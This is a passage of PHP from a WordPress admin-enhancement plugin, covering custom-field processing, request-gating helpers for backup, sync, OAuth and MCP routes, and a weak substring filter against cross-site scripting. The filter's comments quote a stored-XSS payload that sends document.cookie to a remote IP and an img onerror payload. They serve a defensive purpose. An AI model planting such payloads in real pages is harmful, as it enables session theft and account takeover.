	                    $cf_value_processed[$key][$all_cf_info[$k]['id']]['value'][] = $v;
                    }
                } else {
                    // This is a repeater sub-field (nested repeater). 
                    // Value is an indexed array. We process the sub-sub-field values here.
                    foreach ( $v as $l => $w ) {
                        foreach ( $w as $m => $x ) {
                        	if ( is_array( $x ) ) {
		                    	// Sub-sub-field types: radio | select | checkbox | hyperlink | relationship | term | user
	                            $cf_value_processed[$key][$all_cf_info[$k]['id']][$l][$all_cf_info[$m]['id']]['value'] = $x;
                        	} else {
		                    	// Other sub-sub-field types that has string value
	                            $cf_value_processed[$key][$all_cf_info[$k]['id']][$l][$all_cf_info[$m]['id']]['value'][] = $x;
                        	}
                        }
                    }
                }
            }
        }
        
        return $cf_value_processed;
	}
	
	/**
	 * Best-effort filter for two known cookie-exfil / img-onerror patterns in
	 * user-submitted HTML/JS/CSS. This is not a security boundary — most payloads
	 * pass through. Real protection is the unfiltered_html save gate in
	 * Settings_Sanitization::sanitize_for_options().
	 *
	 * @since 7.8.7
	 * @param string $code Raw HTML/JS/CSS.
	 * @return string Code with matching lines removed.
	 */
	public function sanitize_html_js_css_code( $code ) {
		$code_lines = explode( PHP_EOL, $code );
		$sanitized_code_lines = array();

		foreach ( $code_lines as $code_line ) {
			if ( false !== strpos( $code_line, 'src=' ) && false !== strpos( $code_line, 'document.cookie' ) ) {
				// Do nothing. Do not include the code line in the sanitized code.
				// Example of malicious code: 
				// 1. Stored XSS vulnerability: <script>new Image().src='http://10.5.7.89:8001/index.php?c='+document.cookie</script>
				// This line of code will send cookies from users browser to a remote server for exploitation
			} else if ( false !== strpos( $code_line, '<img' ) && false !== strpos( $code_line, 'src=' ) && false !== strpos( $code_line, 'onerror' ) ) {
				// Do nothing. Do not include the code line in the sanitized code.
				// Example of malicious code: 
				// 1. Stored XSS vulnerability: <img src=x onerror=alert(1)>
				// This may entail account takeover backdoor			
			} else {
				$sanitized_code_lines[] = $code_line;
			}
		}
		
		$sanitized_code = implode( PHP_EOL, $sanitized_code_lines );
		
		return $sanitized_code;
	}

    /**
     * Part of Disable Embeds module
     * Remove all rewrite rules related to embeds.
     * During deactivation / activation.
     *
     * @link https://plugins.trac.wordpress.org/browser/disable-embeds/tags/1.5.0/disable-embeds.php#L86
     * @since 8.0.0
     *
     * @param array $rules WordPress rewrite rules.
     * @return array Rewrite rules without embeds rules.
     */
    public function disable_embeds_rewrites( $rules ) {
        foreach ( $rules as $rule => $rewrite ) {
            if ( false !== strpos( $rewrite, 'embed=true' ) ) {
                unset( $rules[ $rule ] );
            }
        }

        return $rules;
    }
    
    /**
     * Get an indexed array of public post type slug => label pairs
     * 
     * @since 8.0.1
     */
    public function get_public_post_type_slugs() {
        $asenha_public_post_types = array();
        $public_post_type_names = get_post_types( array( 'public' => true ), 'names' );

        foreach( $public_post_type_names as $post_type_name ) {
            $post_type_object = get_post_type_object( $post_type_name );
            $asenha_public_post_types[$post_type_name] = $post_type_object->label;
        }

        asort( $asenha_public_post_types ); // sort by value, ascending   
        
        return $asenha_public_post_types;
    }

	/**
	 * Whether the current request is a Site Backup and Migration loopback worker.
	 *
	 * Password Protection and Maintenance Mode gate unauthenticated admin-ajax.php
	 * and REST. Site Backup workers are nopriv loopbacks, so they must reach
	 * those handlers without cookies. Backup, restore, migration, and transfer
	 * workers authenticate with an HMAC token. The sync worker runs only when
	 * stored params exist for the sync id. The no-auth sync progress poll is
	 * included so a pull can keep reporting after the login cookie is replaced.
	 *
	 * Only those AJAX actions and the REST backup/worker route are allowed.
	 * Frontend requests with a spoofed ?action= query arg are not. Signed sync
	 * REST routes are handled by is_site_sync_rest_request__premium_only().
	 *
	 * @since 9.1.2
	 *
	 * @return bool
	 */
	public function is_site_backup_worker_request__premium_only() {
		$options = get_option( ASENHA_SLUG_U, array() );

		if ( ! is_array( $options ) ) {
			return false;
		}

		if ( ! array_key_exists( 'site_backup_migration', $options ) || empty( $options['site_backup_migration'] ) ) {
			return false;
		}

		if ( function_exists( 'wp_doing_ajax' ) && wp_doing_ajax() ) {
			$action = isset( $_REQUEST['action'] ) ? sanitize_key( wp_unslash( $_REQUEST['action'] ) ) : ''; // phpcs:ignore WordPress.Security.NonceVerification.Recommended

			$worker_actions = array(
				'asenha_process_backup_async',
				'asenha_process_restore_async',
				'asenha_process_migration_async',
				'asenha_process_import_from_url_async',
				'asenha_process_transfer_async',
				'asenha_create_transfer_package_async',
				'asenha_sync_process_async',
				'asenha_sync_get_progress_noauth',
			);

			return in_array( $action, $worker_actions, true );
		}

		$rest_route = '';
		if ( isset( $GLOBALS['wp']->query_vars['rest_route'] ) ) {
			$rest_route = (string) $GLOBALS['wp']->query_vars['rest_route'];
		}

		if ( '' === $rest_route ) {
			return false;
		}

		$rest_route = ltrim( $rest_route, '/' );
		$rest_route = rtrim( $rest_route, '/' );

		return ( 0 === strpos( $rest_route, 'asenha/v1/backup/worker' ) );
	}

	/**
	 * Whether the current request is a Site Backup sync REST route.
	 *
	 * Password Protection and Maintenance Mode gate unauthenticated REST.
	 * Push and pull call asenha/v1/sync/* without a WordPress login. Those
	 * routes authenticate later with the X-ASE-Sig HMAC, so the gate must let
	 * the request reach that check. Matching is a prefix with a slash boundary,
	 * so asenha/v1/sync does not also allow asenha/v1/sync-extra. Transfer and
	 * storage routes stay gated.
	 *
	 * @since 9.1.4
	 *
	 * @return bool
	 */
	public function is_site_sync_rest_request__premium_only() {
		$options = get_option( ASENHA_SLUG_U, array() );

		if ( ! is_array( $options ) ) {
			return false;
		}

		if ( ! array_key_exists( 'site_backup_migration', $options ) || empty( $options['site_backup_migration'] ) ) {
			return false;
		}

		$rest_route = '';
		if ( isset( $GLOBALS['wp']->query_vars['rest_route'] ) ) {
			$rest_route = (string) $GLOBALS['wp']->query_vars['rest_route'];
		}

		$rest_route = ltrim( $rest_route, '/' );
		$rest_route = rtrim( $rest_route, '/' );

		if ( '' === $rest_route ) {
			return false;
		}

		return $this->path_matches_boundary( $rest_route, 'asenha/v1/sync' );
	}

	/**
	 * Whether the current request is the ALTCHA challenge REST route.
	 *
	 * Password Protection and Maintenance Mode gate unauthenticated REST.
	 * The ALTCHA widget fetches /wp-json/altcha/v1/challenge while logged out
	 * (login, comments, forms), so that namespace must pass those gates.
	 * Matching copies Disable REST API: substring strpos against altcha/v1.
	 *
	 * @since 9.1.3
	 *
	 * @return bool
	 */
	public function is_altcha_challenge_rest_request__premium_only() {
		$rest_route = '';
		if ( isset( $GLOBALS['wp']->query_vars['rest_route'] ) ) {
			$rest_route = (string) $GLOBALS['wp']->query_vars['rest_route'];
		}

		$rest_route = ltrim( $rest_route, '/' );
		$rest_route = rtrim( $rest_route, '/' );

		if ( '' === $rest_route ) {
			return false;
		}

		return ( false !== strpos( $rest_route, 'altcha/v1' ) );
	}

	/**
	 * Whether the current request is a Novamira OAuth handshake.
	 *
	 * Password Protection and Maintenance Mode gate anonymous traffic.
	 * Novamira must still be able to discover the authorization server,
	 * register a public client, and exchange a device or authorization code.
	 * Matching is a prefix with a slash boundary, so mcp/novamira does not
	 * also allow mcp/novamira-oauth, and mcp/novamira-oauth-extra stays gated.
	 * Well-known documents are matched on the request path, including
	 * subdirectory installs and path-inserted subpaths.
	 *
	 * @since 9.1.4
	 *
	 * @return bool
	 */
	public function is_novamira_auth_request() {
		$rest_route = '';
		if ( isset( $GLOBALS['wp']->query_vars['rest_route'] ) ) {
			$rest_route = (string) $GLOBALS['wp']->query_vars['rest_route'];
		}

		$rest_route = ltrim( $rest_route, '/' );
		$rest_route = rtrim( $rest_route, '/' );

		if ( '' !== $rest_route ) {
			$rest_prefixes = array(
				'novamira/v1/oauth',
				'mcp/novamira-oauth',
				'mcp/novamira',
			);

			foreach ( $rest_prefixes as $rest_prefix ) {
				if ( $this->path_matches_boundary( $rest_route, $rest_prefix ) ) {
					return true;
				}
			}
		}

		$request_uri_raw = isset( $_SERVER['REQUEST_URI'] ) ? sanitize_text_field( wp_unslash( $_SERVER['REQUEST_URI'] ) ) : '';
		$request_uri_parts = explode( '?', $request_uri_raw );
		$request_path = $request_uri_parts[0];

		if ( '' === $request_path ) {
			return false;
		}

		$well_known_paths = array(
			'/.well-known/oauth-authorization-server',
			'/.well-known/oauth-protected-resource',
		);

		foreach ( $well_known_paths as $well_known_path ) {
			$position = strpos( $request_path, $well_known_path );
			if ( false === $position ) {
				continue;
			}

			$remainder = substr( $request_path, $position + strlen( $well_known_path ) );
			if ( '' === $remainder || '/' === $remainder[0] ) {
				return true;
			}
		}

		return false;
	}

	/**
	 * Whether the current request is the MCP Toolkit HTTP endpoint.
	 *
	 * Password Protection and Maintenance Mode gate anonymous REST.
	 * MCP Toolkit lists its tools at mcp/mcp-adapter-default-server.
	 * Matching is a prefix with a slash boundary, so a lookalike such as
	 * mcp/mcp-adapter-default-server-extra stays gated. The adapter still
	 * requires a logged-in user before it returns tools.
	 *
	 * @since 9.1.4
	 *
	 * @return bool
	 */
	public function is_mcp_toolkit_auth_request() {
		$rest_route = '';
		if ( isset( $GLOBALS['wp']->query_vars['rest_route'] ) ) {
			$rest_route = (string) $GLOBALS['wp']->query_vars['rest_route'];
		}

		$rest_route = ltrim( $rest_route, '/' );
		$rest_route = rtrim( $rest_route, '/' );

		if ( '' === $rest_route ) {
			return false;
		}

		return $this->path_matches_boundary( $rest_route, 'mcp/mcp-adapter-default-server' );
	}

	/**
	 * Copy a Basic Authorization header into PHP_AUTH_USER and PHP_AUTH_PW.
	 *
	 * LiteSpeed and similar hosts often omit HTTP_AUTHORIZATION from $_SERVER
	 * until a later request API can see it. Core copies that key in
	 * wp_fix_server_vars(), which has already run by the time this plugin
	 * loads. Application Passwords then never run, and MCP Toolkit rejects
	 * tools/list as an anonymous request.
	 *
	 * @since 9.1.4
	 *
	 * @return void
	 */
	public function recover_basic_auth_from_request_headers() {
		if ( isset( $_SERVER['PHP_AUTH_USER'] ) || isset( $_SERVER['PHP_AUTH_PW'] ) ) {
			return;
		}

		if ( ! isset( $_SERVER['HTTP_AUTHORIZATION'] ) && ! isset( $_SERVER['REDIRECT_HTTP_AUTHORIZATION'] ) ) {
			$header = $this->authorization_header_from_request_headers();
			if ( '' !== $header ) {
				$_SERVER['HTTP_AUTHORIZATION'] = $header;
			}
		}

		if ( function_exists( 'wp_populate_basic_auth_from_authorization_header' ) ) {
			wp_populate_basic_auth_from_authorization_header();
		}
	}

	/**
	 * Application Password failure from the current request, if auth was attempted.
	 *
	 * Set while determining the current user. Password Protection and
	 * Maintenance Mode must return this error instead of their own gate.
	 *
	 * @since 9.1.4
	 *
	 * @return WP_Error|null
	 */
	public function get_application_password_authentication_error() {
		global $wp_rest_application_password_status;

		if ( is_wp_error( $wp_rest_application_password_status ) ) {
			return $wp_rest_application_password_status;
		}

		return null;
	}

	/**
	 * Authorization header from getallheaders() or apache_request_headers().
	 *
	 * @since 9.1.4
	 *
	 * @return string Header value, or an empty string when it is absent.
	 */
	private function authorization_header_from_request_headers() {
		$headers = array();

		if ( function_exists( 'getallheaders' ) ) {
			$found = getallheaders();
			if ( is_array( $found ) ) {
				$headers = $found;
			}
		} elseif ( function_exists( 'apache_request_headers' ) ) {
			$found = apache_request_headers();
			if ( is_array( $found ) ) {
				$headers = $found;
			}
		}

		foreach ( $headers as $name => $value ) {
			if ( 'authorization' === strtolower( (string) $name ) && is_string( $value ) ) {
				return $value;
			}
		}

		return '';
	}

	/**
	 * Whether a path equals a prefix or continues with a slash.
	 *
	 * @since 9.1.4
	 *
	 * @param string $path   Path or REST route, without a query string.
	 * @param string $prefix Allowed prefix, without a trailing slash.
	 * @return bool
	 */
	private function path_matches_boundary( $path, $prefix ) {
		if ( $path === $prefix ) {
			return true;
		}

		return 0 === strpos( $path, $prefix . '/' );
	}

	/**
	 * Mask a sensitive key for settings UI display (asterisks + trailing visible chars).
	 *
	 * @since 9.0.3
	 *
	 * @param string $key     Full key value.
	 * @param int    $visible Number of trailing characters to leave visible. Default 5.
	 * @return string Masked key, or empty string when $key is empty.
	 */
	public function asenha_mask_sensitive_key( $key, $visible = 5 ) {
		$key = (string) $key;
		$len = strlen( $key );

		if ( 0 === $len ) {
			return '';
		}

		$visible = \absint( $visible );

		if ( $len <= $visible ) {
			return str_repeat( '*', $len );
		}

		return str_repeat( '*', $len - $visible ) . substr( $key, -$visible );
	}
}